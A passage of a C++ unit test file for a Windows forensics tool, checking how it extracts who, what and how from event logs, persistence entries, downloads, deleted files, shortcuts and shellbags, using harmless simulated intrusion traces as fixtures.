		   both named "System32" by the display table, kept apart; a user
		   folder in its profile; an identifier not known: nothing. */
		const std::wstring savedDrive = conf.systemDrive;
		const auto savedProfiles = conf.profiles;
		conf.systemDrive = L"C:";
		conf.profiles = { { L"S-1-5-21-1-2-3-1000", L"C:\\Users\\wac" } };
		check(knownFolderPath(L"{1AC14E77-02E7-4E5D-B744-2EB1AE5198B7}\\cmd.exe", L"") == L"C:\\Windows\\System32\\cmd.exe"
		      && knownFolderPathFor(L"{d65231b0-b2f1-4857-a4ce-a8e7c6ea7d27}\\cmd.exe", L"", WindowsBits::Bits64)
		         == L"C:\\Windows\\SysWOW64\\cmd.exe"
		      && knownFolderPathFor(L"{d65231b0-b2f1-4857-a4ce-a8e7c6ea7d27}\\cmd.exe", L"", WindowsBits::Bits32)
		         == L"C:\\Windows\\System32\\cmd.exe"
		      && knownFolderPathFor(L"{d65231b0-b2f1-4857-a4ce-a8e7c6ea7d27}\\cmd.exe", L"", WindowsBits::Unknown).empty()
		      && trans_guid_to_wstring(L"{d65231b0-b2f1-4857-a4ce-a8e7c6ea7d27}") == L"SystemX86"
		      && knownFolderPath(L"{A77F5D77-2E2B-44C3-A6A2-ABA601054A51}\\Tool.lnk", L"S-1-5-21-1-2-3-1000")
		         == L"C:\\Users\\wac\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Tool.lnk"
		      && knownFolderPath(L"{A77F5D77-2E2B-44C3-A6A2-ABA601054A51}\\Tool.lnk", L"S-1-5-21-9").empty()
		      && knownFolderPath(L"{00000000-0000-0000-0000-000000000000}\\x.exe", L"").empty()
		      && contextNtfs(L"c:\\x.exe", 1234, 5) == L"C:|1234|5" && contextNtfs(L"x.exe", 1, 1).empty(),
		      "context: known folders on their real folder, SystemX86 by the examined Windows' bitness, named apart (B-085)");
		const RecordContext byPath = srumContext(L"C:\\Tools\\a.exe", L"S-1-5-19", L"ApplicationTimeline");
		const RecordContext byName = srumContext(L"!!svchost.exe!2045/05/31:04:32:22!1b148![Wcmsvc]", L"", L"NetworkUsage");
		const RecordContext byApp = srumContext(L"Microsoft.WindowsStore_22.0_x64__8wekyb3d8bbwe", L"", L"ApplicationTimeline");
		check(byPath.kind == ContextKind::Execution && byPath.subject.path == L"C:\\Tools\\a.exe" && byPath.actor.sid == L"S-1-5-19"
		      && byName.kind == ContextKind::Network && byName.subject.name == L"svchost.exe" && byName.subject.path.empty()
		      && byApp.subject.software == L"Microsoft.WindowsStore_22.0_x64__8wekyb3d8bbwe"
		      && byPath.evidence == L"C:\\Windows\\System32\\sru\\SRUDB.dat",
		      "srum: an application by its path, its name alone or its identifier; network tables: Network (B-085)");

		// B-086: the program of a command line, its arguments left.
		check(commandProgram(L"\"C:\\Program Files\\A B\\x.exe\" -s") == L"C:\\Program Files\\A B\\x.exe"
		      && commandProgram(L"C:\\Program Files\\A B\\x.exe -s --k") == L"C:\\Program Files\\A B\\x.exe"
		      && commandProgram(L"%SystemRoot%\\System32\\svchost.exe -k netsvcs") == L"%SystemRoot%\\System32\\svchost.exe"
		      && commandProgram(L"C:\\Windows\\system32\\rundll32.exe C:\\x.dll,Entry") == L"C:\\Windows\\system32\\rundll32.exe"
		      && commandProgram(L"notepad file.txt") == L"notepad",
		      "context: a command line's program, quoted or with spaces, its arguments left (B-086)");
		// A service's ImagePath relative to the Windows folder (a driver, measured: KslD).
		check(serviceProgram(L"system32\\drivers\\KslD.sys") == L"C:\\Windows\\system32\\drivers\\KslD.sys"
		      && serviceProgram(L"\\SystemRoot\\System32\\drivers\\x.sys") == L"C:\\Windows\\System32\\drivers\\x.sys"
		      && serviceProgram(L"\"C:\\Program Files\\A\\svc.exe\" -k") == L"C:\\Program Files\\A\\svc.exe",
		      "context: a service's program, a relative ImagePath read from the Windows folder (B-086)");

		/* B-086: the role table. A 4688: who started what, from which parent,
		   in which session; a 4624: who logged on, the session, how; a 4732: the
		   group and its new member; a 7045: the service's program apart from its
		   arguments; Sysmon 1: hashes and process GUIDs; an identifier not in
		   the table: no Context; "-" is no value. */
		auto event = [](const wchar_t* provider, unsigned long long id,
		                std::vector<std::pair<std::wstring, std::wstring>> data) {
			EventRoleInput e;
			e.provider = provider;
			e.id = id;
			e.data = std::move(data);
			e.evidence = L"C:\\Windows\\System32\\winevt\\Logs\\Security.evtx";
			return eventContext(e);
		};
		const RecordContext created = event(L"Microsoft-Windows-Security-Auditing", 4688, {
			{ L"SubjectUserSid", L"S-1-5-21-1-2-3-1000" }, { L"SubjectLogonId", L"0x3e8a1" },
			{ L"NewProcessId", L"0x1c4" }, { L"NewProcessName", L"C:\\Windows\\System32\\cmd.exe" },
			{ L"ProcessId", L"0x9f0" }, { L"CommandLine", L"cmd /c whoami" }, { L"TargetUserSid", L"S-1-0-0" },
			{ L"TargetLogonId", L"0x0" }, { L"ParentProcessName", L"C:\\Windows\\explorer.exe" } });
		check(created.kind == ContextKind::Execution && created.subject.path == L"C:\\Windows\\System32\\cmd.exe"
		      && created.actor.sid == L"S-1-5-21-1-2-3-1000" && created.actor.logonId == L"0x3e8a1"
		      && created.actor.process.pidKnown && created.actor.process.pid == 0x1c4
		      && created.how.parent.path == L"C:\\Windows\\explorer.exe" && created.how.parent.pid == 0x9f0
		      && created.how.commandLine == L"cmd /c whoami"
		      && created.evidence == L"C:\\Windows\\System32\\winevt\\Logs\\Security.evtx",
		      "events: a 4688's roles, the null SID and 0x0 of its target taken for no value (B-086)");
		const RecordContext logon = event(L"Microsoft-Windows-Security-Auditing", 4624, {
			{ L"SubjectUserSid", L"S-1-5-18" }, { L"TargetUserSid", L"S-1-5-21-1-2-3-1000" }, { L"TargetUserName", L"wac" },
			{ L"TargetDomainName", L"WAC-TEST" }, { L"TargetLogonId", L"0x3e8a1" }, { L"LogonType", L"10" },
			{ L"IpAddress", L"192.168.1.20" }, { L"WorkstationName", L"-" } });
		check(logon.kind == ContextKind::Logon && logon.subject.sid == L"S-1-5-21-1-2-3-1000" && logon.subject.user == L"WAC-TEST\\wac"
		      && logon.actor.logonId == L"0x3e8a1" && logon.how.logonType == 10 && logon.how.remoteAddress == L"192.168.1.20"
		      && logon.how.host.empty() && logon.actor.sid.empty(),
		      "events: a 4624's account, session and origin; the service that logged it is not the actor (B-086)");
		// SYSTEM's own logon at boot is of type 0: a value, written.
		const RecordContext boot = event(L"Microsoft-Windows-Security-Auditing", 4624, {
			{ L"TargetUserSid", L"S-1-5-18" }, { L"TargetLogonId", L"0x3e7" }, { L"LogonType", L"0" } });
		Json bootRecord = Json::obj();
		addContext(bootRecord, boot);
		check(boot.how.logonTypeKnown && boot.how.logonType == 0 && bootRecord.dump().find(L"\"LogonType\": 0") != std::wstring::npos,
		      "events: a logon of type 0 (SYSTEM at boot) keeps its type (B-086)");
		const RecordContext member = event(L"Microsoft-Windows-Security-Auditing", 4732, {
			{ L"MemberSid", L"S-1-5-21-1-2-3-1001" }, { L"TargetSid", L"S-1-5-32-544" }, { L"TargetUserName", L"Administrators" },
			{ L"TargetDomainName", L"Builtin" }, { L"SubjectUserSid", L"S-1-5-21-1-2-3-1000" } });
		check(member.kind == ContextKind::Account && member.subject.sid == L"S-1-5-32-544" && member.related.size() == 1
		      && member.related[0].role == L"Member" && member.related[0].sid == L"S-1-5-21-1-2-3-1001"
		      && member.actor.sid == L"S-1-5-21-1-2-3-1000",
		      "events: a 4732's group, its new member and who added it (B-086)");
		const RecordContext service = event(L"Service Control Manager", 7045, {
			{ L"ServiceName", L"WacWitness" }, { L"ImagePath", L"\"C:\\wac test\\svc.exe\" -run" }, { L"AccountName", L"LocalSystem" } });
		check(service.kind == ContextKind::Installation && service.subject.path == L"C:\\wac test\\svc.exe"
		      && service.subject.name == L"WacWitness" && service.how.commandLine == L"\"C:\\wac test\\svc.exe\" -run"
		      && service.actor.sid.empty() && service.actor.user.empty(),
		      "events: a 7045's program apart from its arguments, its account not taken for the actor (B-086)");
		const RecordContext sysmon = event(L"Microsoft-Windows-Sysmon", 1, {
			{ L"ProcessGuid", L"{aa}" }, { L"ProcessId", L"452" }, { L"Image", L"C:\\Tools\\a.exe" },
			{ L"Hashes", L"SHA1=11,MD5=22,SHA256=33,IMPHASH=44" }, { L"User", L"WAC-TEST\\wac" }, { L"LogonId", L"0x3e8a1" },
			{ L"ParentProcessGuid", L"{bb}" }, { L"ParentImage", L"C:\\Windows\\explorer.exe" } });
		check(sysmon.kind == ContextKind::Execution && sysmon.subject.sha256 == L"33" && sysmon.subject.md5 == L"22"
		      && sysmon.subject.sha1 == L"11" && sysmon.actor.process.guid == L"{aa}" && sysmon.actor.process.pid == 452
		      && sysmon.how.parent.guid == L"{bb}" && sysmon.actor.user == L"WAC-TEST\\wac",
		      "events: Sysmon 1's hashes and process GUIDs (B-086)");
		check(event(L"Microsoft-Windows-Security-Auditing", 5379, { { L"SubjectUserSid", L"S-1-5-18" } }).kind == ContextKind::None
		      && event(L"Microsoft-Windows-Kernel-Cache", 104, {}).kind == ContextKind::None,
		      "events: an identifier the table does not hold gets no Context (B-086)");

		/* B-087: arrivals. The host of a URL; a Zone.Identifier's file from
		   its HostUrl; a BITS job's files, source and notified program; a web
		   download and a local file visited; a message's attachment. */
		check(urlHost(L"http://User@Example.COM:8080/x?y") == L"example.com" && urlHost(L"https://[::1]:443/") == L"[::1]"
		      && urlHost(L"not a url").empty(),
		      "context: the host of a URL, lower case, without user nor port (B-087)");
		// A member by its path, "" when one is missing: a test fails, it does not crash.
		auto at = [](const Json* j, std::initializer_list<const wchar_t*> path) {
			for (const wchar_t* key : path) j = j ? j->find(key) : nullptr;
			return j ? j->text() : std::wstring();
		};
		ZoneIdentifier zone;
		zone.path = L"C:\\Users\\wac\\Downloads\\x.exe";
		zone.values = { { L"ZoneId", L"3" }, { L"HostUrl", L"https://dl.example.com/x.exe" } };
		const Json zoneRecord = zone.toJson();   // kept: a pointer into a temporary would dangle
		const Json* zoneContext = zoneRecord.find(L"Context");
		check(at(zoneContext, { L"Kind" }) == L"Arrival"
		      && at(zoneContext, { L"Subject", L"Path" }) == L"C:\\Users\\wac\\Downloads\\x.exe"
		      && at(zoneContext, { L"How", L"Host" }) == L"dl.example.com"
		      && at(zoneContext, { L"Evidence", L"Path" }) == L"C:\\Users\\wac\\Downloads\\x.exe:Zone.Identifier",
		      "zone identifiers: the file arrived from its HostUrl, the stream for evidence (B-087)");
		BitsFile first, second;
		first.id = L"f1"; first.parsed = true; first.source = L"http://bits.example.com/a.bin"; first.destination = L"C:\\Temp\\a.bin";
		second.id = L"f2"; second.parsed = true; second.source = L"http://bits.example.com/b.bin"; second.destination = L"C:\\Temp\\b.bin";
		BitsJob job;
		job.parsed = true; job.type = 0; job.ownerSid = L"S-1-5-18"; job.notifyProgram = L"C:\\Windows\\System32\\cmd.exe";
		job.fileIds = { L"f1", L"f2" };
		const Json jobRecord = job.toJson({ first, second });
		const Json* jobContext = jobRecord.find(L"Context");
		check(at(jobContext, { L"Kind" }) == L"Arrival" && at(jobContext, { L"Subject", L"Path" }) == L"C:\\Temp\\a.bin"
		      && jobContext && jobContext->find(L"Related") && jobContext->find(L"Related")->size() == 2
		      && at(jobContext, { L"How", L"Host" }) == L"bits.example.com" && at(jobContext, { L"Actor", L"Sid" }) == L"S-1-5-18",
		      "bits: the files a download brought, its source, the program notified, the owner (B-087)");
		WebClientRecord download, visit;
		download.type = L"Download"; download.sid = L"S-1-5-21-1-2-3-1000"; download.source = L"C:\\Users\\wac\\History";
		download.fields = Json::obj();
		download.fields.add(L"Url", Json::str(L"https://cdn.example.com/setup.exe"));
		download.fields.add(L"TargetPath", Json::str(L"C:\\Users\\wac\\Downloads\\setup.exe"));
		visit.type = L"CacheEntry"; visit.fields = Json::obj();
		visit.fields.add(L"Url", Json::str(L"Visited: wac@file:///C:/Users/wac/Documents/report.docx"));
		WebClientRecord ie;   // the WebCache's iedownload: URL and saved path nested in Download
		ie.type = L"CacheEntry"; ie.fields = Json::obj();
		ie.fields.add(L"Url", Json::str(L"iedownload:{0BA49E81-E028-11F1-902D-5254006C2D9F}"));
		Json nested = Json::obj();
		nested.add(L"Url", Json::str(L"http://127.0.0.1:8765/ie/wac-dl-ie.txt"));
		nested.add(L"TargetPath", Json::str(L"C:\\Users\\wac\\Downloads\\wac-dl-ie.txt"));
		ie.fields.add(L"Download", std::move(nested));
		const RecordContext ieSaved = ie.context();
		check(ieSaved.kind == ContextKind::Arrival && ieSaved.subject.path == L"C:\\Users\\wac\\Downloads\\wac-dl-ie.txt"
		      && ieSaved.how.url == L"http://127.0.0.1:8765/ie/wac-dl-ie.txt",
		      "web: Internet Explorer's download, its URL and saved path nested in Download (B-087)");
		const RecordContext saved = download.context(), opened = visit.context();
		check(saved.kind == ContextKind::Arrival && saved.subject.path == L"C:\\Users\\wac\\Downloads\\setup.exe"
		      && saved.how.host == L"cdn.example.com"
		      && opened.kind == ContextKind::Access && opened.subject.path == L"C:\\Users\\wac\\Documents\\report.docx"
		      && opened.how.url.empty(),
		      "web: a download arrived from its URL; a local file visited is an access to that file (B-087)");
		Json message = Json::obj();
		Json attachments = Json::arr();
		Json attachment = Json::obj();
		attachment.add(L"FileName", Json::str(L"invoice.pdf.exe"));
		attachment.add(L"Sha256", Json::str(L"ab12"));
		attachments.push(std::move(attachment));
		message.add(L"SenderAddress", Json::str(L"x@example.com"));
		message.add(L"Attachments", std::move(attachments));
		addMessageContext(message, L"S-1-5-21-1-2-3-1000", L"C:\\Users\\wac\\mail.pst");
		const Json* mailContext = message.find(L"Context");
		check(at(mailContext, { L"Kind" }) == L"Arrival" && mailContext && mailContext->find(L"Related")
		      && mailContext->find(L"Related")->size() == 2
		      && mailContext->dump().find(L"\"Sha256\": \"ab12\"") != std::wstring::npos
		      && mailContext->dump().find(L"\"Role\": \"Sender\"") != std::wstring::npos,
		      "emails: a message's attachments by name and SHA-256, its sender, the mailbox for evidence (B-087)");

		/* B-088: persistence. A user's command on their profile; the hive of a
		   record; a service hosted by svchost (its DLL is the code run); a task
		   whose first action is a COM handler (its name stays the task's); a
		   value list; a WMI command line consumer. */
		check(userCommandProgram(L"\"%APPDATA%\\Tool\\t.exe\" /min", L"S-1-5-21-1-2-3-1000")
		         == L"C:\\Users\\wac\\AppData\\Roaming\\Tool\\t.exe"
		      && userCommandProgram(L"%windir%\\system32\\SecurityHealthSystray.exe", L"") == L"C:\\Windows\\system32\\SecurityHealthSystray.exe"
		      && hiveEvidence(L"NTUSER.DAT", L"S-1-5-21-1-2-3-1000") == L"C:\\Users\\wac\\NTUSER.DAT"
		      && hiveEvidence(L"UsrClass.dat", L"S-1-5-21-1-2-3-1000") == L"C:\\Users\\wac\\AppData\\Local\\Microsoft\\Windows\\UsrClass.dat"
		      && hiveEvidence(L"SOFTWARE", L"") == L"C:\\Windows\\System32\\config\\SOFTWARE",
		      "context: a user's command on their profile, a record's hive by its name (B-088)");
		ServiceStruct hosted;
		hosted.serviceName = L"WacSvc";
		hosted.serviceBinary = L"%SystemRoot%\\system32\\svchost.exe -k netsvcs -p";
		hosted.serviceDll = L"C:\\wac\\evil.dll";
		hosted.serviceFailureCommand = L"C:\\wac\\again.exe";
		const Json hostedRecord = hosted.toJson();
		const Json* hostedContext = hostedRecord.find(L"Context");
		check(at(hostedContext, { L"Kind" }) == L"Persistence" && at(hostedContext, { L"Subject", L"Path" }) == L"C:\\wac\\evil.dll"
		      && at(hostedContext, { L"Subject", L"Name" }) == L"WacSvc"
		      && hostedContext && hostedContext->dump().find(L"C:\\\\Windows\\\\system32\\\\svchost.exe") != std::wstring::npos
		      && hostedContext->dump().find(L"\"Role\": \"FailureCommand\"") != std::wstring::npos,
		      "services: a hosted service's DLL as the subject, svchost and its failure command beside it (B-088)");
		ScheduledTask task;
		task.path = L"\\Wac\\Task";
		task.runAsSid = L"S-1-5-21-1-2-3-1000";
		Action com, exec;
		com.type = L"ComHandler"; com.classId = L"{11111111-2222-3333-4444-555555555555}";
		exec.type = L"Exec"; exec.command = L"%LOCALAPPDATA%\\w\\run.exe"; exec.arguments = L"-q";
		task.actions = { com, exec };
		const Json taskRecord = task.toJson();
		const Json* taskContext = taskRecord.find(L"Context");
		check(at(taskContext, { L"Subject", L"Name" }) == L"\\Wac\\Task"
		      && at(taskContext, { L"Subject", L"Path" }) == L"C:\\Users\\wac\\AppData\\Local\\w\\run.exe"
		      && at(taskContext, { L"How", L"CommandLine" }) == L"%LOCALAPPDATA%\\w\\run.exe -q"
		      && taskContext && taskContext->dump().find(L"\"Role\": \"ComHandler\"") != std::wstring::npos,
		      "tasks: the task named by its path, its Exec program the subject even after a COM handler (B-088)");
		PersistenceEntry appInit;
		appInit.mechanism = L"AppInit_DLLs"; appInit.hive = L"SOFTWARE";
		appInit.values = { L"C:\\wac\\a.dll", L"C:\\wac\\b.dll" };
		const Json appInitRecord = appInit.toJson();
		const Json* appInitContext = appInitRecord.find(L"Context");
		check(at(appInitContext, { L"Subject", L"Path" }) == L"C:\\wac\\a.dll" && at(appInitContext, { L"Subject", L"Name" }) == L"AppInit_DLLs"
		      && appInitContext && appInitContext->find(L"Related") && appInitContext->find(L"Related")->size() == 1,
		      "persistence: a mechanism's first value the subject, the others beside it (B-088)");
		WmiSubscriptionObject consumer;
		consumer.kind = L"Consumer"; consumer.className = L"CommandLineEventConsumer";
		consumer.values = { { L"Name", Json::str(L"WacConsumer") },
		                    { L"CommandLineTemplate", Json::str(L"C:\\Windows\\System32\\cmd.exe /c echo x") } };
		const Json consumerRecord = consumer.toJson();
		const Json* consumerContext = consumerRecord.find(L"Context");
		check(at(consumerContext, { L"Subject", L"Path" }) == L"C:\\Windows\\System32\\cmd.exe"
		      && at(consumerContext, { L"Subject", L"Name" }) == L"WacConsumer"
		      && at(consumerContext, { L"How", L"CommandLine" }) == L"C:\\Windows\\System32\\cmd.exe /c echo x",
		      "wmi: a command line consumer's program, its name and its command (B-088)");

		/* B-089: the file system. A record of the $MFT, free or in use, its
		   other names beside it; a deleted file, its SHA-256 only when its
		   content is whole; the bin's index and its copy; a FAT entry. */
		MftEntry freed;
		freed.entry = 64;
		freed.sequence = 3;
		freed.inUse = false;
		const Json freedRecord = freed.toJson(L"C:\\Users\\wac\\x.txt", true, { L"C:\\Users\\wac\\y.txt" }, L"C:");
		const Json* freedContext = freedRecord.find(L"Context");
		check(at(freedContext, { L"Kind" }) == L"Deletion" && at(freedContext, { L"Subject", L"Path" }).empty()
		      && at(freedContext, { L"Subject", L"Ntfs" }) == L"C:|64|2" && at(freedContext, { L"Evidence", L"Path" }) == L"C:\\$MFT"
		      && freedContext && freedContext->dump().find(L"\"Role\": \"HardLink\"") != std::wstring::npos
		      && freedContext->dump().find(L"C:\\\\Users\\\\wac\\\\y.txt") != std::wstring::npos,
		      "mft: a free record a deletion, by the NTFS identity the file had — one sequence before —, "
		      "its path the record's own, not written twice; its other name beside it (B-089)");
		check(subjectPathIfDifferent(L"C:\\Users\\wac\\x.txt").empty() && subjectPathIfDifferent(L"c:\\x.txt") == L"C:\\x.txt",
		      "mft, usn: a record's path in the Context's form not written again; one the form changes written (B-089)");
		MftEntry live;
		live.entry = 70;
		live.sequence = 1;
		live.inUse = true;
		const Json liveRecord = live.toJson(L"C:\\?\\part", false, {}, L"C:");
		const Json* liveContext = liveRecord.find(L"Context");
		check(at(liveContext, { L"Kind" }) == L"Presence" && at(liveContext, { L"Subject", L"Path" }).empty()
		      && at(liveContext, { L"Subject", L"Ntfs" }) == L"C:|70|1",
		      "mft: a record in use a presence; an incomplete path not written (B-089)");
		Json recovered = Json::obj();
		addDeletedContext(recovered, L"C:\\Users\\wac\\gone.exe", L"C:|80|2", L"ab12", L"C:\\$MFT");
		Json renamed = Json::obj();
		addDeletedContext(renamed, L"C:\\old.txt", L"C:|81|1", L"", L"C:\\:$I30", L"C:\\new.txt");
		Json carved = Json::obj();
		addDeletedContext(carved, L"", L"", L"", rawVolumeEvidence(L"C:"));
		const Json* recoveredContext = recovered.find(L"Context");
		const Json* renamedContext = renamed.find(L"Context");
		const Json* carvedContext = carved.find(L"Context");
		check(at(recoveredContext, { L"Kind" }) == L"Deletion" && at(recoveredContext, { L"Subject", L"Path" }) == L"C:\\Users\\wac\\gone.exe"
		      && at(recoveredContext, { L"Subject", L"Sha256" }) == L"ab12" && at(recoveredContext, { L"Subject", L"Ntfs" }) == L"C:|80|2",
		      "deleted files: a whole content's SHA-256 in the subject (B-089)");
		check(at(renamedContext, { L"Kind" }) == L"Modification" && at(renamedContext, { L"Subject", L"Sha256" }).empty()
		      && renamedContext && renamedContext->dump().find(L"\"Role\": \"CurrentName\"") != std::wstring::npos
		      && renamedContext->dump().find(L"C:\\\\new.txt") != std::wstring::npos,
		      "deleted files: a name now another's is a renaming, the current name beside it (B-089)");
		check(at(carvedContext, { L"Kind" }) == L"Deletion" && at(carvedContext, { L"Subject", L"Path" }).empty()
		      && at(carvedContext, { L"Evidence", L"Path" }) == L"\\\\.\\C:",
		      "deleted files: a carved file, read raw on its volume (B-089)");
		RecycledFile bin;
		bin.indexFile = L"C:\\$Recycle.Bin\\S-1-5-21-1-2-3-1000\\$IAB12CD.exe";
		bin.sid = L"S-1-5-21-1-2-3-1000";
		bin.version = 2;
		bin.originalPath = L"C:\\Users\\wac\\evil.exe";
		const Json binRecord = bin.toJson();
		const Json* binContext = binRecord.find(L"Context");
		check(at(binContext, { L"Kind" }) == L"Deletion" && at(binContext, { L"Subject", L"Path" }) == L"C:\\Users\\wac\\evil.exe"
		      && at(binContext, { L"Actor", L"Sid" }) == L"S-1-5-21-1-2-3-1000"
		      && at(binContext, { L"Evidence", L"Path" }) == L"C:\\$Recycle.Bin\\S-1-5-21-1-2-3-1000\\$IAB12CD.exe"
		      && binContext && binContext->dump().find(L"$Recycle.Bin\\\\S-1-5-21-1-2-3-1000\\\\$RAB12CD.exe") != std::wstring::npos,
		      "recycle bin: the original path deleted by the folder's user, the $R copy beside it (B-089)");
		RecycledFile info2;
		info2.indexFile = L"C:\\RECYCLER\\S-1-5-21-1-2-3-1000\\INFO2";
		info2.recycledName = L"Dc1.txt";
		info2.originalPath = L"C:\\a.txt";
		const Json info2Record = info2.toJson();
		const Json* info2Context = info2Record.find(L"Context");
		check(info2Context && info2Context->dump().find(L"RECYCLER\\\\S-1-5-21-1-2-3-1000\\\\Dc1.txt") != std::wstring::npos,
		      "recycle bin: Windows XP's copy named by INFO2 (B-089)");
		FatVolumeEntry present, erased;
		present.volume = erased.volume = L"I:";
		present.entry.path = L"\\DIR\\kept.txt";
		erased.entry.path = L"\\_ONE.TXT";
		erased.entry.deleted = erased.entry.nameIncomplete = true;
		const Json presentRecord = present.toJson(), erasedRecord = erased.toJson();
		const Json* presentContext = presentRecord.find(L"Context");
		const Json* erasedContext = erasedRecord.find(L"Context");
		check(at(presentContext, { L"Kind" }) == L"Presence" && at(presentContext, { L"Subject", L"Path" }) == L"I:\\DIR\\kept.txt"
		      && at(presentContext, { L"Evidence", L"Path" }) == L"\\\\.\\I:"
		      && at(erasedContext, { L"Kind" }) == L"Deletion" && at(erasedContext, { L"Subject", L"Path" }).empty(),
		      "fat: an entry present or deleted, a name without its first letter not written (B-089)");

		/* B-090: accesses. A location in each form a source writes it; a
		   shortcut's target and volume; a folder's path walked down its
		   shell items; Office's document; a typed path, a search; a Timeline
		   activity; an indexed item by its URL, not its translated name. */
		const std::wstring wac = L"S-1-5-21-1-2-3-1000";
		auto located = [&](const std::wstring& cited, const std::wstring& sid) {
			RecordContext c;
			setCitedLocation(c, cited, sid);
			return c;
		};
		check(located(L"%USERPROFILE%/Documents/x.docm", wac).subject.path == L"C:\\Users\\wac\\Documents\\x.docm"
		      && located(L"file:///C:/A%20B/x.txt", L"").subject.path == L"C:\\A B\\x.txt"
		      && located(L"file:C:/Users/wac/50%25.txt", L"").subject.path == L"C:\\Users\\wac\\50%25.txt"
		      && located(L"https://Docs.Example.com/x.docx", wac).how.host == L"docs.example.com"
		      && located(L"https://Docs.Example.com/x.docx", wac).subject.path.empty()
		      && located(L"\\\\Srv\\share\\x", L"").how.host == L"srv" && located(L"\\\\Srv\\share\\x", L"").subject.path.empty()
		      && located(L"\\\\?\\C:\\x", L"").subject.path == L"C:\\x",
		      "context: a location by path, user variable, file: URL (encoded or the indexer's raw), URL, share (B-090)");
		std::vector<uint8_t> lnk(76, 0);
		lnk[0] = 0x4C;
		const uint8_t LINK_CLSID[16] = { 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46 };
		std::memcpy(lnk.data() + 4, LINK_CLSID, 16);
		lnk[20] = 0x02;                                    // HasLinkInfo
		auto put32 = [&](uint32_t v) { for (int i = 0; i < 4; ++i) lnk.push_back((uint8_t)(v >> (8 * i))); };
		const std::string document = "E:\\exfil\\plan.docx";
		const uint32_t volumeIdSize = 0x11, basePath = 0x1C + volumeIdSize;
		const uint32_t suffix = basePath + (uint32_t)document.size() + 1;
		put32(suffix + 1); put32(0x1C); put32(1); put32(0x1C); put32(basePath); put32(0); put32(suffix);
		put32(volumeIdSize); put32(2); put32(0x0A1B2C3D); put32(0x10);   // a removable volume, its serial
		lnk.push_back(0);
		for (char c : document) lnk.push_back((uint8_t)c);
		lnk.push_back(0);
		lnk.push_back(0);
		put32(0);
		RecentDoc recentShortcut(lnk.data(), lnk.size(), L"\\Users\\wac\\AppData\\Roaming\\Microsoft\\Windows\\Recent\\plan.lnk", wac);
		const RecordContext openedContext = recentShortcut.context();
		check(openedContext.kind == ContextKind::Access && openedContext.subject.path == L"E:\\exfil\\plan.docx"
		      && openedContext.how.volumeSerial == L"0A1B2C3D" && openedContext.actor.sid == wac
		      && openedContext.evidence == L"C:\\Users\\wac\\AppData\\Roaming\\Microsoft\\Windows\\Recent\\plan.lnk",
		      "shortcut: an access of its target, the volume by its serial, its user, the .lnk the evidence (B-090)");
		// A shellbag's folder: the volume C:\, then "wac docs" with its $MFT reference (block 0xbeef0004, version 9).
		std::vector<uint8_t> volumeItem(25, 0);
		volumeItem[0] = 25;
		volumeItem[2] = 0x2F;
		std::memcpy(volumeItem.data() + 3, "C:\\", 3);
		const std::wstring longName = L"wac docs";
		const size_t blockSize = 46 + (longName.size() + 1) * 2 + 2, blockAt = 24;
		std::vector<uint8_t> folderItem(blockAt + blockSize + 2, 0);
		writeLittleEndian<uint16_t>(folderItem.data(), (uint16_t)folderItem.size());
		folderItem[2] = 0x31;                              // a folder, its primary name in ASCII
		writeLittleEndian<uint16_t>(folderItem.data() + 12, 0x10);
		std::memcpy(folderItem.data() + 14, "WACDOC~1", 9);   // the 8.3 name; the long name prevails
		uint8_t* block = folderItem.data() + blockAt;
		writeLittleEndian<uint16_t>(block, (uint16_t)blockSize);
		writeLittleEndian<uint16_t>(block + 2, 9);
		writeLittleEndian<uint32_t>(block + 4, 0xBEEF0004);
		writeLittleEndian<uint16_t>(block + 16, 0x2E);
		writeLittleEndian<uint64_t>(block + 20, (5ULL << 48) | 0x1234);
		for (size_t i = 0; i < longName.size(); ++i) writeLittleEndian<uint16_t>(block + 46 + 2 * i, (uint16_t)longName[i]);
		writeLittleEndian<uint16_t>(folderItem.data() + folderItem.size() - 2, (uint16_t)blockAt);
		IdList volumeList(volumeItem.data(), 0), folderList(folderItem.data(), 0);
		ShellItemPath place;
		stepShellItemPath(place, volumeList);
		const std::wstring root = place.path;
		stepShellItemPath(place, folderList);
		check(root == L"C:\\" && place.path == L"C:\\wac docs" && place.mftEntry == 0x1234 && place.mftSequence == 5,
		      "shellbags: a folder's path from its volume down its long names, its $MFT reference (B-090)");
		ShellItemPath lost;
		stepShellItemPath(lost, folderList);
		check(lost.path.empty() && lost.lastName == L"wac docs", "shellbags: a folder no volume placed has a name, no path (B-090)");
		// "This PC\Documents" ({D3162B92-…}, a shell CLSID): the user's Documents, the folder below it.
		const uint8_t DOCUMENTS[16] = { 0x92, 0x2B, 0x16, 0xD3, 0x65, 0x93, 0x7A, 0x46, 0x95, 0x6B, 0x92, 0x70, 0x3A, 0xCA, 0x08, 0xAF };
		std::vector<uint8_t> rootItem(0x14, 0);
		rootItem[0] = 0x14;
		rootItem[2] = 0x1F;
		rootItem[3] = 0x48;
		std::memcpy(rootItem.data() + 4, DOCUMENTS, 16);
		IdList rootList(rootItem.data(), 0);
		ShellItemPath documents;
		documents.sid = wac;
		stepShellItemPath(documents, rootList);
		stepShellItemPath(documents, folderList);
		ShellItemPath nobody;
		stepShellItemPath(nobody, rootList);
		check(documents.path == L"C:\\Users\\wac\\Documents\\wac docs" && nobody.path.empty()
		      && knownFolderPath(L"{5E6C858F-0E22-4760-9AFE-EA3317B67173}\\notes.txt", wac) == L"C:\\Users\\wac\\notes.txt",
		      "shellbags: This PC's Documents in its user's profile, the folder below it; no account, no path; "
		      "the profile itself (B-090)");
		TrustRecord trusted;
		trusted.sid = wac;
		trusted.document = L"%USERPROFILE%/Documents/wac-macro-test.docm";
		const Json trustedRecord = trusted.toJson();
		const Json* trustedContext = trustedRecord.find(L"Context");
		check(at(trustedContext, { L"Kind" }) == L"Access"
		      && at(trustedContext, { L"Subject", L"Path" }) == L"C:\\Users\\wac\\Documents\\wac-macro-test.docm"
		      && at(trustedContext, { L"Actor", L"Sid" }) == wac && at(trustedContext, { L"Evidence", L"Path" }) == L"C:\\Users\\wac\\NTUSER.DAT",
		      "office: the trusted document on its user's profile (B-090)");
		ExplorerInput typed, searched;
		typed.sid = searched.sid = wac;
		typed.kind = InputKind::TypedPath;
		typed.text = L"\\\\wac-test.invalid\\share";
		searched.text = L"C:\\not a path, a search";
		const Json typedRecord = typed.toJson(), searchedRecord = searched.toJson();
		const Json* typedContext = typedRecord.find(L"Context");
		const Json* searchedContext = searchedRecord.find(L"Context");
